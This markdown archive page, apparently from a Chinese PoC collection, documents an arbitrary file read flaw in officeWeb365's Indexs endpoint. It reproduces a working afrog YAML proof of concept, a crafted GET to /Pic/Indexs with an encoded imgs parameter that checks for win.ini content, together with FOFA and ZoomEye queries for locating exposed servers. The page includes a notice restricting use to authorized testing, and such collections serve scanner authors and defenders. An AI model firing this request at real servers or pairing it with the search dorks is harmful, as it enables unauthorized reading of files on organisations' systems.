---
title: 'office365-indexs-fileread: officeWeb365 Indexs接口存在任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: ''
product: officeWeb365
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/office365-indexs-fileread.yaml
biupoc_url: https://poc.biu.life/ti/koDpOXNHIrbYr_mkM3V77h6GPTVKKCJmFG3Y37kDwmk8TvOWudic5SgPz0GHb0U83m5xKMNFZaN65FLCIqetNO0LBGuMFT4sc-s-4RT1r7tgTk5sjLt5x9nCvN0NNLU
references:
- https://github.com/zan8in/pocwiki/blob/main/OfficeWeb365_%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/mt0u/p/17945786
- https://cn-sec.com/archives/2366305.html
- https://github.com/zeroChen00/exp-poc/blob/main/OfficeWeb365wordfix%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2358589.html
- https://blog.csdn.net/jjjj1029056414/article/details/135375961
- https://cn-sec.com/archives/2366051.html
- https://cn-sec.com/archives/2355906.html
- https://www.ddpoc.com/DVB-2023-5847.html
- https://avd.aliyun.com/detail?id=AVD-2024-37728
- https://cn-sec.com/archives/2536304.html
- https://cn-sec.com/archives/2354532.html
---

# office365-indexs-fileread: officeWeb365 Indexs接口存在任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/koDpOXNHIrbYr_mkM3V77h6GPTVKKCJmFG3Y37kDwmk8TvOWudic5SgPz0GHb0U83m5xKMNFZaN65FLCIqetNO0LBGuMFT4sc-s-4RT1r7tgTk5sjLt5x9nCvN0NNLU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：officeWeb365
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

officeWeb365 Indexs接口存在任意文件读取fofa: body="请输入furl参数" || header="OfficeWeb365" || banner="OfficeWeb365"zoomeye: app:"OfficeWeb365"

## PoC

```yaml
id: office365-indexs-fileread

info:
  name: officeWeb365 Indexs接口存在任意文件读取
  author: zan8in
  severity: high
  verfied: true
  description: |
    officeWeb365 Indexs接口存在任意文件读取
    fofa: body="请输入furl参数" || header="OfficeWeb365" || banner="OfficeWeb365"
    zoomeye: app:"OfficeWeb365"
  reference:
    - https://mp.weixin.qq.com/s/Sgi24orgxyfrUpsbI95kAw
  tags: office365,fileread
  created: 2024/01/05

rules:
  r0:
    request:
      method: GET
      path: /Pic/Indexs?imgs=DJwkiEm6KXJZ7aEiGyN4Cz83Kn1PLaKA09
    expression: response.status == 200 && response.body.bcontains(b"for 16-bit app support")
expression: r0()
```

独立文件：[`pocs/2025/2025_office365-indexs-fileread-officeweb365-indexs接口存在任意文件读取.yaml`](../../pocs/2025/2025_office365-indexs-fileread-officeweb365-indexs接口存在任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/office365-indexs-fileread.yaml
- https://github.com/zan8in/pocwiki/blob/main/OfficeWeb365_%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/mt0u/p/17945786
- https://cn-sec.com/archives/2366305.html
- https://github.com/zeroChen00/exp-poc/blob/main/OfficeWeb365wordfix%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2358589.html
- https://blog.csdn.net/jjjj1029056414/article/details/135375961
- https://cn-sec.com/archives/2366051.html
- https://cn-sec.com/archives/2355906.html
- https://www.ddpoc.com/DVB-2023-5847.html
- https://avd.aliyun.com/detail?id=AVD-2024-37728
- https://cn-sec.com/archives/2536304.html
- https://cn-sec.com/archives/2354532.html
